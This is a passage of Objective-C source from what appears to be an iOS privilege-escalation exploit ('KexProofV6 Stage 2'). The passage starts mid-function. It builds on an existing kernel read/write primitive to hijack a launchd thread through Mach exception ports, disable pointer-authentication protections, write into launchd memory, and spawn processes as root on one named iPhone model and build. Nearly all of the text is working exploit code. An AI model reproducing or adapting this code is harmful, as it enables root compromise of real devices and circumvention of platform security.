                                bootTag.UTF8String, outVerdict, outSummary)) {
        return NO;
    }

    NSString *ptLocal = [scratchDir stringByAppendingPathComponent:@"kp6_worker_pt.bin"];
    uint64_t tmpBuf = 0;
    mach_port_t workerPort = MACH_PORT_NULL;
    mach_port_t workerExPort = MACH_PORT_NULL;
    BOOL resumed = NO;
    BOOL ready = NO;

    @try {
        uint64_t ma[1] = { 0x1000 };
        uint64_t mr = 0;
        if (!KPRSessionCall(&boot, mallocFn, ma, 1, NULL, 0, 6000, &mr, report, "wrk.malloc") ||
            !KPRIsPlausibleUserPtr(mr)) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_MALLOC_FAIL";
            if (outSummary) *outSummary = @"worker boot malloc failed";
            return NO;
        }
        tmpBuf = mr;

        uint64_t ptSlot = tmpBuf;
        uint64_t strNameAddr = tmpBuf + 0x200;
        uint64_t pathAddr = tmpBuf + 0x500;
        uint64_t zero = 0;
        if (!KPRPlantBytes(&boot, setjmpFn, ptSlot, &zero, sizeof(zero), report, "wrk.zpt") ||
            !KPRPlantString(&boot, setjmpFn, strNameAddr, "strlen", report, "wrk.symname") ||
            !KPRPlantString(&boot, setjmpFn, pathAddr, ptLocal.UTF8String, report, "wrk.ptpath")) {
            return NO;
        }

        // Resolve strlen inside launchd via dlsym so launchd signs start_routine with its own IA key.
        uint64_t dlArgs[2] = { (uint64_t)(intptr_t)RTLD_DEFAULT, strNameAddr };
        uint64_t signedStrlen = 0;
        if (!KPRSessionCall(&boot, dlsymFn, dlArgs, 2, NULL, 0, 6000, &signedStrlen, report, "wrk.dlsym_strlen") ||
            (signedStrlen & 0x7fffffffffULL) != strlenFn || !KPRIsFnVA(signedStrlen & 0x7fffffffffULL)) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_DLSYM_FAIL";
            if (outSummary) *outSummary = @"worker dlsym(strlen) failed";
            return NO;
        }
        BOOL hasPAC = ((signedStrlen >> 39) != 0);
        [report appendFormat:@"  [%s] dlsym(strlen)=0x%llx bare=0x%llx hasPAC=%d\n",
         tag ? tag : "wrk", (unsigned long long)signedStrlen, (unsigned long long)strlenFn, hasPAC];

        // Start suspended at genuine signed strlen(0x1000) so _pthread_start runs cleanly and
        // strlen faults synchronously in __PAGEZERO without calling thread_set_state from launchd.
        uint64_t ca[4] = { ptSlot, 0, signedStrlen, 0x1000 };
        uint64_t cr = 0;
        if (!KPRSessionCall(&boot, ptCreateSuspFn, ca, 4, NULL, 0, 6000, &cr, report, "wrk.pt_create_susp") ||
            KPRRetInt32(cr) != 0) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_PTHREAD_FAIL";
            if (outSummary) *outSummary = @"pthread_create_suspended_np failed";
            return NO;
        }
        usleep(50000);

        uint32_t lo = 0, hi = 0;
        if (!KPRReadRemoteU32ViaFile(&boot, openFn, writeFn, closeFn, ptSlot, pathAddr, ptLocal, &lo, report, "wrk.pt_lo") ||
            !KPRReadRemoteU32ViaFile(&boot, openFn, writeFn, closeFn, ptSlot + 4, pathAddr, ptLocal, &hi, report, "wrk.pt_hi")) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_PT_READ_FAIL";
            if (outSummary) *outSummary = @"worker pthread_t readback failed";
            return NO;
        }
        uint64_t ptVal = ((uint64_t)hi << 32) | (uint64_t)lo;
        if (!KPRIsPlausibleUserPtr(ptVal)) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_PT_INVALID";
            if (outSummary) *outSummary = @"worker pthread_t invalid";
            return NO;
        }

        uint64_t mpArgs[1] = { ptVal };
        uint64_t mpRaw = 0;
        if (!KPRSessionCall(&boot, ptMachThrFn, mpArgs, 1, NULL, 0, 6000, &mpRaw, report, "wrk.mach_thr")) {
            return NO;
        }
        workerPort = (mach_port_t)KPRRetInt32(mpRaw);
        if (!workerPort) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_PORT_FAIL";
            if (outSummary) *outSummary = @"worker mach thread port null";
            return NO;
        }

        uint64_t workerThr = KPRThreadByPort(launchdTask, workerPort);
        uint64_t workerTro = workerThr ? KPRTroForThread(workerThr) : 0;
        uint64_t troTask = workerTro ? KPRReadKObjPtr(workerTro + kKPRTROTaskOff) : 0;
        uint32_t ctid = 0;
        if (workerThr) KPRRead32(workerThr + kKPRThreadCtIDOff, &ctid);
        [report appendFormat:@"  [%s] worker port=0x%x thr=0x%llx tro=0x%llx ctid=%u\n",
         tag ? tag : "wrk", workerPort, (unsigned long long)workerThr, (unsigned long long)workerTro, ctid];
        if (!workerThr || !workerTro || troTask != launchdTask || !ctid) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_KOBJ_FAIL";
            if (outSummary) *outSummary = @"worker thread kernel resolution failed";
            return NO;
        }

        if (!hasPAC && !KPRDisableUserJOP(workerThr, report)) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_JOP_FAIL";
            if (outSummary) *outSummary = @"worker jop-disable failed";
            return NO;
        }

        workerExPort = KPRCreateExceptionPort();
        if (!workerExPort) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_EXPORT_FAIL";
            if (outSummary) *outSummary = @"worker exception port create failed";
            return NO;
        }

        BOOL unsafe = NO;
        BOOL installed = KPRInstallActions(selfTask, workerThr, workerTro, slide, workerExPort, &unsafe, report);
        [report appendFormat:@"  [%s] worker install=%d unsafe=%d exPort=0x%x\n",
         tag ? tag : "wrk", installed, unsafe, workerExPort];
        if (!installed) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_INSTALL_FAIL";
            if (outSummary) *outSummary = @"worker exception port install failed";
            return NO;
        }

        KPRPortSlot *slot = KPRFindOrAllocSlot(workerExPort);
        if (slot) {
            pthread_mutex_lock(&slot->lock);
            slot->task = launchdTask;
            slot->thread = workerThr;
            slot->tro = workerTro;
            slot->actionsPtr = KPRReadKObjPtr(workerTro + kKPRTROExcActionsOff);
            slot->exitOnException = YES;
            slot->exitFn = exitFn;
            pthread_mutex_unlock(&slot->lock);
        }

        uint64_t ra[1] = { (uint64_t)workerPort };
        uint64_t rr = 0;
        if (!KPRSessionCall(&boot, thrResumeFn, ra, 1, NULL, 0, 6000, &rr, report, "wrk.resume") ||
            KPRRetInt32(rr) != 0) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_RESUME_FAIL";
            if (outSummary) *outSummary = @"worker thread_resume failed";
            return NO;
        }
        resumed = YES;

        uint64_t fa[1] = { tmpBuf };
        uint64_t fr = 0;
        KPRSessionCall(&boot, freeFn, fa, 1, NULL, 0, 5000, &fr, report, "wrk.free_boot");
        tmpBuf = 0;

        BOOL bootRestored = KPRSessionStop(&boot, report, bootTag.UTF8String);
        [report appendFormat:@"  [%s] boot thread restored=%d; waiting worker bootExc\n",
         tag ? tag : "wrk", bootRestored];

        KPRExcMsg bootExc;
        if (!KPRWaitException(workerExPort, &bootExc, 5000)) {
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_BOOTEXC_TIMEOUT";
            if (outSummary) *outSummary = @"worker boot exception timeout";
            return NO;
        }
        if (bootExc.exception != EXC_BAD_ACCESS) {
            [report appendFormat:@"  [%s] unexpected worker bootExc=%u pc=0x%llx; exiting worker\n",
             tag ? tag : "wrk", bootExc.exception, (unsigned long long)bootExc.threadState.__pc];
            if (KPRDisableUserJOP(workerThr, report) && KPRClearInMachException(workerThr, 3)) {
                KPRThreadState64 est = bootExc.threadState;
                est.__x[0] = 0;
                est.__pc = exitFn;
                est.__lr = kKPRFakeLR;
                est.__flags = 0x1;
                KPRSendReply(&bootExc, &est, 0);
            }
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_BOOTEXC_UNEXPECTED";
            if (outSummary) *outSummary = @"unexpected worker boot exception";
            return NO;
        }

        if (hasPAC && !KPRDisableUserJOP(workerThr, report)) {
            [report appendFormat:@"  [%s] post-boot jop-disable failed; exiting worker\n", tag ? tag : "wrk"];
            if (KPRClearInMachException(workerThr, 3)) {
                KPRThreadState64 est = bootExc.threadState;
                est.__x[0] = 0;
                est.__pc = exitFn;
                est.__lr = kKPRFakeLR;
                est.__flags = 0x1;
                KPRSendReply(&bootExc, &est, 0);
            }
            if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_JOP_FAIL";
            if (outSummary) *outSummary = @"worker post-boot jop-disable failed";
            return NO;
        }

        ws->exPort = workerExPort;
        ws->thread = workerThr;
        ws->tro = workerTro;
        ws->task = launchdTask;
        ws->pending = bootExc;
        ws->havePending = YES;
        ws->haveOriginal = NO;
        ws->active = YES;
        ready = YES;
        [report appendFormat:@"  [%s] worker ready (launchd thr[1] free): thr=0x%llx pc=0x%llx sp=0x%llx\n",
         tag ? tag : "wrk", (unsigned long long)workerThr,
         (unsigned long long)bootExc.threadState.__pc,
         (unsigned long long)bootExc.threadState.__sp];
        return YES;
    } @finally {
        unlink(ptLocal.fileSystemRepresentation);
        if (boot.active) {
            if (!resumed && workerPort && thrTermFn && boot.havePending) {
                uint64_t ta[1] = { (uint64_t)workerPort };
                uint64_t tr = 0;
                KPRSessionCall(&boot, thrTermFn, ta, 1, NULL, 0, 5000, &tr, report, "wrk.term_unresumed");
            }
            if (tmpBuf && boot.havePending) {
                uint64_t fa[1] = { tmpBuf };
                uint64_t fr = 0;
                KPRSessionCall(&boot, freeFn, fa, 1, NULL, 0, 5000, &fr, report, "wrk.free_cleanup");
            }
            KPRSessionStop(&boot, report, bootTag.UTF8String);
        }
        if (!ready && workerExPort) {
            KPRSlotHardStop(workerExPort);
        }
    }
}

BOOL KPRLaunchdWorkerSessionStop(KPRSession *ws, int64_t fnAdjust,
                                 NSMutableString *report, const char *tag) {
    if (!ws || !ws->exPort) return NO;
    ws->active = NO;
    if (!ws->havePending) {
        if (KPRWaitException(ws->exPort, &ws->pending, 5000)) {
            ws->havePending = YES;
        }
    }
    BOOL cleanExit = NO;
    if (ws->havePending) {
        uint64_t exitFn = KPRTargetFn(KPRFnAddr("pthread_exit"), fnAdjust);
        if (exitFn && KPRClearInMachException(ws->thread, 3)) {
            KPRThreadState64 st = ws->pending.threadState;
            st.__x[0] = 0;
            st.__pc = exitFn;
            st.__lr = kKPRFakeLR;
            st.__flags = 0x1;
            cleanExit = KPRSendReply(&ws->pending, &st, 0);
        }
        // If exit reply not sent, keep reply send-once right open so worker stays suspended
        // instead of turning a failed exception reply into a fatal signal for launchd.
        ws->havePending = NO;
    }
    KPRSlotHardStop(ws->exPort);
    [report appendFormat:@"  [%s] worker stopped cleanExit=%d slotRetired=1\n", tag ? tag : "wrk", cleanExit];
    return cleanExit;
}

static volatile int gKPRSpinStop = 0;

static void *KPRSpinThreadMain(void *arg) {
    (void)arg;
    while (!__atomic_load_n(&gKPRSpinStop, __ATOMIC_RELAXED)) {
        __asm__ __volatile__("yield" ::: "memory");
    }
    return NULL;
}

uint64_t KPRLocalSharedCacheSlide(void) {
    void *sym = dlsym(RTLD_DEFAULT, "getpid");
    uint64_t target = ((uint64_t)(uintptr_t)sym) & 0x7fffffffffULL;
    if (!target) return 0;
    uint32_t count = _dyld_image_count();
    for (uint32_t i = 0; i < count; i++) {
        const struct mach_header_64 *mh =
            (const struct mach_header_64 *)_dyld_get_image_header(i);
        if (!mh || mh->magic != MH_MAGIC_64 || mh->ncmds > 256) continue;
        intptr_t slide = _dyld_get_image_vmaddr_slide(i);
        const struct load_command *lc =
            (const struct load_command *)((const uint8_t *)mh + sizeof(*mh));
        for (uint32_t c = 0; c < mh->ncmds; c++) {
            if (!lc || lc->cmdsize < sizeof(struct load_command)) break;
            if (lc->cmd == LC_SEGMENT_64) {
                const struct segment_command_64 *seg =
                    (const struct segment_command_64 *)lc;
                uint64_t start = seg->vmaddr + (uint64_t)slide;
                if (target >= start && target < start + seg->vmsize) {
                    return (uint64_t)slide;
                }
            }
            lc = (const struct load_command *)((const uint8_t *)lc + lc->cmdsize);
        }
    }
    return 0;
}

uint64_t KPRTargetFn(uint64_t localFn, int64_t adjust) {
    if (!localFn) return 0;
    uint64_t v = (uint64_t)((int64_t)localFn + adjust) & 0x7fffffffffULL;
    return v;
}

BOOL KPRPlantBytes(KPRSession *s, uint64_t setjmpFn, uint64_t dstAddr,
                   const void *bytes, size_t len,
                   NSMutableString *report, const char *label) {
    if (!s || !setjmpFn || !dstAddr || (!bytes && len > 0)) return NO;
    const uint8_t *src = (const uint8_t *)bytes;
    size_t offset = 0;
    while (offset < len) {
        uint64_t chunk[10];
        memset(chunk, 0, sizeof(chunk));
        size_t take = len - offset;
        if (take > kKPRSpillStride) take = kKPRSpillStride;
        memcpy(chunk, src + offset, take);
        uint64_t a1[1] = { dstAddr + offset };
        uint64_t sret = 0;
        if (!KPRSessionCall(s, setjmpFn, a1, 1, chunk, 10, 6000, &sret, report, label)) {
            return NO;
        }
        offset += kKPRSpillStride;
    }
    return YES;
}

BOOL KPRPlantString(KPRSession *s, uint64_t setjmpFn, uint64_t dstAddr,
                    const char *str, NSMutableString *report,
                    const char *label) {
    if (!str) return NO;
    return KPRPlantBytes(s, setjmpFn, dstAddr, str, strlen(str) + 1, report, label);
}

BOOL KPRReadRemoteU32ViaFile(KPRSession *s, uint64_t openFn, uint64_t writeFn,
                             uint64_t closeFn, uint64_t remoteValAddr,
                             uint64_t remotePathAddr, NSString *localPath,
                             uint32_t *outVal, NSMutableString *report,
                             const char *label) {
    if (!s || !openFn || !writeFn || !closeFn || !remoteValAddr || !remotePathAddr ||
        !localPath.length || !outVal) {
        return NO;
    }
    NSData *empty = [NSData data];
    [empty writeToFile:localPath atomically:NO];
    chmod(localPath.fileSystemRepresentation, 0644);

    uint64_t oa[3] = { remotePathAddr, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 };
    uint64_t fdRaw = 0;
    if (!KPRSessionCall(s, openFn, oa, 3, NULL, 0, 6000, &fdRaw, report, label)) {
        return NO;
    }
    int32_t fd = KPRRetInt32(fdRaw);
    if (fd < 0) return NO;

    uint64_t wa[3] = { (uint64_t)fd, remoteValAddr, sizeof(uint32_t) };
    uint64_t wret = 0;
    BOOL wOK = KPRSessionCall(s, writeFn, wa, 3, NULL, 0, 6000, &wret, report, label);

    uint64_t ca[1] = { (uint64_t)fd };
    uint64_t cret = 0;
    KPRSessionCall(s, closeFn, ca, 1, NULL, 0, 6000, &cret, report, label);

    if (!wOK || (int64_t)wret != (int64_t)sizeof(uint32_t)) return NO;
    NSData *readBack = [NSData dataWithContentsOfFile:localPath];
    if (readBack.length < sizeof(uint32_t)) return NO;
    uint32_t val = 0;
    memcpy(&val, readBack.bytes, sizeof(uint32_t));
    *outVal = val;
    return YES;
}

BOOL KPRLaunchdSpawnAndCapture(KPRSession *s, int64_t fnAdjust,
                               uint64_t workBase, uint64_t pathAddr,
                               const uint64_t *extraArgs, int nExtraArgs,
                               NSString *scratchDir, NSString *tag,
                               int maxWaitMs, BOOL killIfStillRunning,
                               KPRSpawnResult *outResult,
                               NSMutableString *report) {
    // Note: Keep original KPRLaunchdSpawnAndCapture signature intact.
    return KPRLaunchdSpawnAndCaptureHooks(s, fnAdjust, workBase, pathAddr,
                                          extraArgs, nExtraArgs, scratchDir, tag,
                                          maxWaitMs, killIfStillRunning,
                                          nil, nil, outResult, report, 0);
}

BOOL KPRLaunchdSpawnAndCaptureHooks(KPRSession *s, int64_t fnAdjust,
                                    uint64_t workBase, uint64_t pathAddr,
                                    const uint64_t *extraArgs, int nExtraArgs,
                                    NSString *scratchDir, NSString *tag,
                                    int maxWaitMs, BOOL killIfStillRunning,
                                    void (^ _Nullable preSpawn)(void),
                                    void (^ _Nullable postSpawn)(void),
                                    KPRSpawnResult *outResult,
                                    NSMutableString *report,
                                    int launchType) {
    if (!outResult) return NO;
    *outResult = (KPRSpawnResult){0};
    outResult->spawnRet = -999;

    if (!s || !workBase || !pathAddr || !scratchDir.length || !tag.length) return NO;

    uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
    if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
    uint64_t memsetFn = KPRTargetFn(KPRFnAddr("memset"), fnAdjust);
    uint64_t openFn = KPRTargetFn(KPRFnAddr("open"), fnAdjust);
    uint64_t writeFn = KPRTargetFn(KPRFnAddr("write"), fnAdjust);
    uint64_t closeFn = KPRTargetFn(KPRFnAddr("close"), fnAdjust);
    uint64_t spawnFn = KPRTargetFn(KPRFnAddr("posix_spawn"), fnAdjust);
    uint64_t faInitFn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_init"), fnAdjust);
    uint64_t faDup2Fn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_adddup2"), fnAdjust);
    uint64_t faDestFn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_destroy"), fnAdjust);
    uint64_t waitpidFn = KPRTargetFn(KPRFnAddr("waitpid"), fnAdjust);
    uint64_t usleepFn = KPRTargetFn(KPRFnAddr("usleep"), fnAdjust);
    uint64_t killFn = KPRTargetFn(KPRFnAddr("kill"), fnAdjust);

    if (!setjmpFn || !memsetFn || !openFn || !writeFn || !closeFn ||
        !spawnFn || !faInitFn || !faDup2Fn || !faDestFn) {
        return NO;
    }

    uint64_t msRet = 0;
    uint64_t msArgs[3] = { workBase, 0, 0x800 };
    if (!KPRSessionCall(s, memsetFn, msArgs, 3, NULL, 0, 6000, &msRet, report, "sp.zero_work")) {
        return NO;
    }

    NSString *localOut = [scratchDir stringByAppendingPathComponent:
                          [NSString stringWithFormat:@"kp6_%@_out.txt", tag]];
    NSString *localPid = [scratchDir stringByAppendingPathComponent:
                          [NSString stringWithFormat:@"kp6_%@_pid.bin", tag]];
    NSString *localStat = [scratchDir stringByAppendingPathComponent:
                           [NSString stringWithFormat:@"kp6_%@_stat.bin", tag]];

    [[NSData data] writeToFile:localOut atomically:NO];
    chmod(localOut.fileSystemRepresentation, 0644);

    uint64_t pidOutAddr = workBase + 0x000;
    uint64_t statusOutAddr = workBase + 0x010;
    uint64_t faAddr = workBase + 0x020;
    uint64_t argvAddr = workBase + 0x040;
    uint64_t envpAddr = workBase + 0x100;
    uint64_t outPathAddr = workBase + 0x200;
    uint64_t pidPathAddr = workBase + 0x400;
    uint64_t statPathAddr = workBase + 0x600;

    const char *outC = localOut.fileSystemRepresentation;
    const char *pidC = localPid.fileSystemRepresentation;
    const char *statC = localStat.fileSystemRepresentation;
    if (strlen(outC) >= 510 || strlen(pidC) >= 510 || strlen(statC) >= 510) {
        unlink(localOut.fileSystemRepresentation);
        return NO;
    }

    @try {
        if (!KPRPlantString(s, setjmpFn, outPathAddr, outC, report, "sp.out_path") ||
            !KPRPlantString(s, setjmpFn, pidPathAddr, pidC, report, "sp.pid_path") ||
            !KPRPlantString(s, setjmpFn, statPathAddr, statC, report, "sp.stat_path")) {
            return NO;
        }

        uint64_t argvData[10];
        memset(argvData, 0, sizeof(argvData));
        argvData[0] = pathAddr;
        for (int i = 0; i < nExtraArgs && i < 8; i++) {
            argvData[1 + i] = extraArgs[i];
        }
        if (!KPRPlantBytes(s, setjmpFn, argvAddr, argvData, sizeof(argvData), report, "sp.argv")) {
            return NO;
        }

        uint64_t oa[3] = { outPathAddr, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 };
        uint64_t fdRaw = 0;
        if (!KPRSessionCall(s, openFn, oa, 3, NULL, 0, 6000, &fdRaw, report, "sp.open_out")) {
            return NO;
        }
        int32_t outFd = KPRRetInt32(fdRaw);
        if (outFd < 0) {
            return NO;
        }

        BOOL faInited = NO;
        uint64_t attrVarAddr = 0;
        BOOL attrInited = NO;
        @try {
            uint64_t ia[1] = { faAddr };
            uint64_t ir = 0;
            int32_t faInitRet = KPRSessionCall(s, faInitFn, ia, 1, NULL, 0, 6000, &ir, report, "sp.fa_init")
                ? KPRRetInt32(ir) : -1;
            if (faInitRet != 0) return NO;
            faInited = YES;

            uint64_t d1a[3] = { faAddr, (uint64_t)outFd, 1 };
            uint64_t d1r = 0;
            if (!KPRSessionCall(s, faDup2Fn, d1a, 3, NULL, 0, 6000, &d1r, report, "sp.fa_dup2_1") ||
                KPRRetInt32(d1r) != 0) {
                return NO;
            }
            uint64_t d2a[3] = { faAddr, (uint64_t)outFd, 2 };
            uint64_t d2r = 0;
            if (!KPRSessionCall(s, faDup2Fn, d2a, 3, NULL, 0, 6000, &d2r, report, "sp.fa_dup2_2") ||
                KPRRetInt32(d2r) != 0) {
                return NO;
            }

            if (launchType > 0) {
                uint64_t attrInitFn = KPRTargetFn(KPRFnAddr("posix_spawnattr_init"), fnAdjust);
                uint64_t setLtFn = KPRTargetFn(KPRFnAddr("posix_spawnattr_set_launch_type_np"), fnAdjust);
                if (attrInitFn && setLtFn) {
                    uint64_t aaddr = workBase + 0x1000;
                    uint64_t zr = 0, zargs[3] = { aaddr, 0, 0x40 };
                    if (KPRSessionCall(s, memsetFn, zargs, 3, NULL, 0, 6000, &zr, report, "sp.attr_zero")) {
                        uint64_t iargs[1] = { aaddr }, ir = 0;
                        BOOL iok = KPRSessionCall(s, attrInitFn, iargs, 1, NULL, 0, 6000, &ir, report, "sp.attr_init");
                        if (iok && KPRRetInt32(ir) == 0) {
                            attrVarAddr = aaddr;
                            attrInited = YES;
                            uint64_t ltargs[2] = { aaddr, (uint64_t)(uint32_t)launchType }, ltr = 0;
                            BOOL lok = KPRSessionCall(s, setLtFn, ltargs, 2, NULL, 0, 6000, &ltr, report, "sp.set_launch_type");
                            [report appendFormat:@"[launchType] set_launch_type_np callOk=%d ret=%d attrVar=0x%llx fn=0x%llx\n",
                                lok, KPRRetInt32(ltr), (unsigned long long)attrVarAddr, (unsigned long long)setLtFn];
                        } else {
                            [report appendFormat:@"[launchType] posix_spawnattr_init failed iok=%d ir=0x%llx\n", iok, (unsigned long long)ir];
                        }
                    }
                } else {
                    [report appendFormat:@"[launchType] missing attr fns init=0x%llx setLt=0x%llx\n",
                     (unsigned long long)attrInitFn, (unsigned long long)setLtFn];
                }
            }
            uint64_t spArgs[6] = { pidOutAddr, pathAddr, faAddr, attrVarAddr, argvAddr, envpAddr };
            uint64_t spRaw = 0;
            if (preSpawn) preSpawn();
            outResult->called = KPRSessionCall(s, spawnFn, spArgs, 6, NULL, 0, 20000, &spRaw, report, "sp.posix_spawn");
            if (postSpawn) postSpawn();
            if (outResult->called) {
                outResult->spawnRet = KPRRetInt32(spRaw);
            }
        } @finally {
            if (faInited) {
                uint64_t faDa[1] = { faAddr };
                uint64_t faDr = 0;
                KPRSessionCall(s, faDestFn, faDa, 1, NULL, 0, 6000, &faDr, report, "sp.fa_destroy");
            }
            if (attrInited && attrVarAddr) {
                uint64_t attrDestroyFn = KPRTargetFn(KPRFnAddr("posix_spawnattr_destroy"), fnAdjust);
                if (attrDestroyFn) {
                    uint64_t da[1] = { attrVarAddr };
                    uint64_t dr = 0;
                    KPRSessionCall(s, attrDestroyFn, da, 1, NULL, 0, 6000, &dr, report, "sp.attr_destroy");
                }
            }
            uint64_t ca[1] = { (uint64_t)outFd };
            uint64_t cr = 0;
            KPRSessionCall(s, closeFn, ca, 1, NULL, 0, 6000, &cr, report, "sp.close_out");
        }

        if (outResult->called && outResult->spawnRet == 0) {
            uint32_t rawPid = 0;
            if (KPRReadRemoteU32ViaFile(s, openFn, writeFn, closeFn,
                                        pidOutAddr, pidPathAddr, localPid,
                                        &rawPid, report, "sp.read_pid")) {
                outResult->childPid = (pid_t)(int32_t)rawPid;
            }
            if (outResult->childPid > 0 && waitpidFn) {
                int elapsed = 0;
                int stepUs = 100000;
                int maxMs = maxWaitMs > 0 ? maxWaitMs : 2000;
                while (elapsed <= maxMs) {
                    uint64_t wpa[3] = { (uint64_t)(int64_t)outResult->childPid, statusOutAddr, (uint64_t)WNOHANG };
                    uint64_t wpr = 0;
                    if (!KPRSessionCall(s, waitpidFn, wpa, 3, NULL, 0, 6000, &wpr, report, "sp.waitpid_nb")) {
                        break;
                    }
                    int32_t wpPid = KPRRetInt32(wpr);
                    if (wpPid == outResult->childPid) {
                        uint32_t rawSt = 0;
                        if (KPRReadRemoteU32ViaFile(s, openFn, writeFn, closeFn,
                                                    statusOutAddr, statPathAddr, localStat,
                                                    &rawSt, report, "sp.read_status")) {
                            outResult->haveWait = YES;
                            outResult->waitStatus = (int32_t)rawSt;
                        }
                        break;
                    }
                    if (wpPid < 0) break;
                    if (elapsed >= maxMs) {
                        outResult->stillRunning = YES;
                        break;
                    }
                    if (usleepFn) {
                        uint64_t ua[1] = { (uint64_t)stepUs };
                        uint64_t ur = 0;
                        KPRSessionCall(s, usleepFn, ua, 1, NULL, 0, 6000, &ur, report, "sp.poll_sleep");
                    }
                    elapsed += stepUs / 1000;
                }

                if (outResult->stillRunning && killIfStillRunning && killFn) {
                    uint64_t ka[2] = { (uint64_t)(int64_t)outResult->childPid, (uint64_t)SIGTERM };
                    uint64_t kr = 0;
                    KPRSessionCall(s, killFn, ka, 2, NULL, 0, 6000, &kr, report, "sp.kill_term");
                    if (usleepFn) {
                        uint64_t ua[1] = { 100000 };
                        uint64_t ur = 0;
                        KPRSessionCall(s, usleepFn, ua, 1, NULL, 0, 6000, &ur, report, "sp.post_kill");
                    }
                    uint64_t wpa[3] = { (uint64_t)(int64_t)outResult->childPid, statusOutAddr, (uint64_t)WNOHANG };
                    uint64_t wpr = 0;
                    if (KPRSessionCall(s, waitpidFn, wpa, 3, NULL, 0, 6000, &wpr, report, "sp.reap_term") &&
                        KPRRetInt32(wpr) == outResult->childPid) {
                        uint32_t rawSt = 0;
                        if (KPRReadRemoteU32ViaFile(s, openFn, writeFn, closeFn,
                                                    statusOutAddr, statPathAddr, localStat,
                                                    &rawSt, report, "sp.read_status_term")) {
                            outResult->haveWait = YES;
                            outResult->waitStatus = (int32_t)rawSt;
                        }
                    }
                }
            }
        }

        NSString *captured = [NSString stringWithContentsOfFile:localOut encoding:NSUTF8StringEncoding error:nil];
        if (!captured) {
            NSData *rawOut = [NSData dataWithContentsOfFile:localOut];
            if (rawOut.length) {
                captured = [[NSString alloc] initWithData:rawOut encoding:NSISOLatin1StringEncoding];
            }
        }
        outResult->childOutput = captured ?: @"";
        return outResult->called;
    } @finally {
        unlink(localOut.fileSystemRepresentation);
        unlink(localPid.fileSystemRepresentation);
        unlink(localStat.fileSystemRepresentation);
    }
}

@interface KPRootRemoteCallModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end

@implementation KPRootRemoteCallModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"stage2.root.launchd_remotecall";
        _title = @"Root (launchd RemoteCall)";
        _subtitle = @"Root code exec in launchd (uid 0) + root-only file write via KRW RemoteCall";
        _icon = @"bolt.shield.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run";
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV6 · Stage 2 Root via launchd RemoteCall ===\n"];

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    [report appendFormat:@"Device: %@ / %@ | pid=%d uid=%d euid=%d\n",
     machine, build, getpid(), getuid(), geteuid()];

    self.lastRunPassed = NO;
    self.statusSummary = @"Failed";

    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        self.statusSummary = @"Target mismatch (not 24A446)";
        [report appendString:@"VERDICT: TARGET_MISMATCH\n"];
        return report;
    }
    if (!krw_is_ready()) {
        self.statusSummary = @"KRW not ready";
        [report appendString:@"BLOCKED: KRW is not initialized. Tap 'KRW (Terminus)' first.\nVERDICT: KRW_NOT_READY\n"];
        return report;
    }

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    BOOL bulkActive = KPS3BeginBulkSession(report);
    if (!bulkActive) {
        self.statusSummary = @"Bulk session unavailable";
        [report appendString:@"VERDICT: BULK_SESSION_UNAVAILABLE\n"];
        return report;
    }

    NSString *verdict = @"ROOT_INTERNAL_ABORT";
    NSString *summary = @"Internal abort";

    @try {
        uint64_t roStart = 0, roEnd = 0;
        KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
        KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
        gKPRROZoneStart = roStart;
        gKPRROZoneEnd = roEnd;
        [report appendFormat:@"KRW base=0x%llx slide=0x%llx RO-zone=[0x%llx..0x%llx)\n",
         (unsigned long long)info.kernelBase, (unsigned long long)slide,
         (unsigned long long)roStart, (unsigned long long)roEnd];
        if (!roStart || roEnd <= roStart) {
            verdict = @"ROZONE_BOUNDS_FAIL";
            summary = @"RO-zone bounds read failed";
        } else {
            // Fail-closed preflight of proc/task/thread/IPC layout before writes.
            uint64_t selfProc = KPFindSelfProc24A446(slide, report);
            uint64_t selfTask = selfProc ? (selfProc + kKPRProcTaskOff) : 0;
            uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
            uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
            mach_port_t selfTaskPort = mach_task_self();
            uint64_t taskPortKobj = KPRThreadByPort(selfTask, selfTaskPort);
            mach_port_t selfMach = mach_thread_self();
            uint64_t selfThreadKobj = selfTask ? KPRThreadByPort(selfTask, selfMach) : 0;
            KPRDeallocPort(selfMach);
